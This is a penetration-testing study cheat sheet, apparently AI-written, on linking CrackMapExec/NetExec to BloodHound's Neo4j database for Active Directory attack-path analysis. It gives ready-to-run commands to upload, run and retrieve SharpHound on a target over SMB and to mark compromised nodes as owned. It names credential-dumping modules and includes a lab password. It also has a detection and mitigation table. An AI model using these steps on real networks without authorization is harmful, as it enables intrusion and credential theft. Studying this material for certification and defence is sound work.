

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "BloodHound"
  - "Post-Exploitation"
date: "2026-09-06"
status: complete
difficulty: intermediate
---

# BloodHound Integration & Asset Tracking

> **🎯 Objective:** Seamlessly integrate CrackMapExec with BloodHound's Neo4j database to automate the collection of domain data and dynamically mark compromised users and computers as "Owned" for advanced attack path analysis.

---

## 📋 Overview

BloodHound uses graph theory to identify complex Active Directory attack paths. By connecting CrackMapExec to the Neo4j backend, pentesters can automatically update the graph in real-time as they compromise new credentials, enabling dynamic queries like "Shortest Path to Domain Admin from Owned Nodes."

**Key Concepts:**
- Neo4j Database Configuration (`cme.conf`)
- Automated SharpHound Deployment (Upload → Execute → Download)
- Automatic User "Owned" Marking
- Manual Computer "Owned" Marking (`bh_owned` module)

---

## 🔍 Phase 1: Configuration & Data Collection

### 1. Configure CME for BloodHound
Edit `~/.cme/cme.conf` to match your Neo4j database credentials.
```ini
[BloodHound]
bh_enabled = True
bh_uri = 127.0.0.1
bh_port = 7687
bh_user = neo4j
bh_pass = <Your_Neo4j_Password>
```

### 2. Automated SharpHound Collection
Use CME to deploy SharpHound, execute it, and retrieve the data without manual RDP/WinRM sessions.
```bash
# Step 1: Upload SharpHound.exe to the target (requires write access, e.g., C$)
nxc smb <target> -u <user> -p '<pass>' --put-file SharpHound.exe C:\SharpHound.exe

# Step 2: Execute SharpHound and verify the zip file was created
nxc smb <target> -u <user> -p '<pass>' -x "C:\SharpHound.exe -c All && dir C:\*_BloodHound.zip"

# Step 3: Download the generated zip file to your attack machine
nxc smb <target> -u <user> -p '<pass>' --get-file C:\20221109095424_BloodHound.zip bloodhound.zip
```
*Note: Import the downloaded `.zip` file into the BloodHound GUI before proceeding.*

---

## 💥 Phase 2: Marking Assets as "Owned"

### 1. Automatic User Marking
Once configured, CME automatically marks **users** as owned in Neo4j when:
* You successfully authenticate with their credentials.
* A module (like `procdump`, `lsassy`, or `nanodump`) extracts their credentials from memory.

```bash
# Simply authenticating will trigger the "Owned" update in Neo4j
nxc smb <target> -u robert -p 'Inlanefreight01!'
# Output: Node ROBERT@INLANEFREIGHT.HTB successfully set as owned in BloodHound
```
> [!WARNING] Limitation
> Automatic marking currently **only works for users**. It does not automatically mark computers as owned, even if you have local admin rights.

### 2. Manual Computer Marking (`bh_owned` Module)
To mark a compromised machine (like a Domain Controller or a jump host) as owned, use the dedicated `bh_owned` module.

```bash
# View module options
nxc smb -M bh_owned --options

# Mark the target computer as owned (provide Neo4j password)
nxc smb <target> -u <user> -p '<pass>' -M bh_owned -o PASS=<Your_Neo4j_Password>
# Output: Node DC01.INLANEFREIGHT.HTB successfully set as owned in BloodHound
```

---

## 🗺️ Exam Mental Model

```text
Configure cme.conf -> Deploy SharpHound via CME -> Import to BloodHound GUI -> Compromise User (Auto-marked) -> Compromise Machine (Manual mark via bh_owned) -> Run "Shortest Path to Domain Admin from Owned" Query.
```

> [!SUCCESS] BloodHound Integration Rule of Thumb
> Always run the `bh_owned` module immediately after gaining local administrator access to a critical server. A compromised computer node often unlocks entirely new attack paths (like unconstrained delegation or resource-based constrained delegation) that user nodes alone cannot reveal.

---

## 🛡️ Defensive Perspective

| Attack / Activity | Detection | Mitigation |
|---|---|---|
| SharpHound Execution | Sysmon Event ID 1 (Process Creation) for `SharpHound.exe` or `rundll32.exe` executing collection routines. | Deploy EDR rules to block or alert on known BloodHound collector binaries. Monitor for unusual LDAP queries (e.g., requesting all group memberships). |
| Neo4j Database Modification | Unusual network traffic from endpoint hosts to the Neo4j port (7687) originating from non-administrator accounts. | Restrict Neo4j database access to specific management subnets. Monitor for Cypher queries that update node properties (e.g., `SET n.owned = true`). |
| LSASS Dumping for Cred Harvesting | Sysmon Event ID 10 (ProcessAccess) targeting `lsass.exe`. | Enable Windows Defender Credential Guard. Restrict administrative logons to dedicated, highly monitored jump servers. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. CME must be configured in `~/.cme/cme.conf` with valid Neo4j credentials to enable BloodHound integration.
> 2. The SharpHound collection process can be fully automated via CME using `--put-file`, `-x`, and `--get-file`.
> 3. CME **automatically** marks *users* as owned upon successful authentication or credential dumping.
> 4. CME **does not** automatically mark *computers* as owned. You must use the `-M bh_owned` module for machines.
> 5. Marking assets as owned is critical for running dynamic "Shortest Path" Cypher queries in BloodHound.

---

## 🔗 Related Topics

- [[Active Directory: BloodHound Cypher Queries]]
- [[Post-Exploitation: SharpHound Collection Methods]]
- [[Active Directory: Unconstrained & Constrained Delegation]]
- [[Neo4j: Database Administration & Security]]

---

## 🧪 Practice

- [ ] Edit your `~/.cme/cme.conf` file to enable and configure the BloodHound integration.
- [ ] Use CME to upload, execute, and download a SharpHound collection zip file from a target.
- [ ] Import the zip file into BloodHound and verify the graph is populated.
- [ ] Authenticate with a new user via CME and verify in BloodHound that the user node is now marked as "Owned".
- [ ] Use the `-M bh_owned` module to manually mark a compromised computer node as "Owned".
```

Let me know if you are ready to move on to the **Popular Modules** or **Vulnerability Scan Modules** sections, or if you want to dive into writing custom Cypher queries for your newly "Owned" nodes!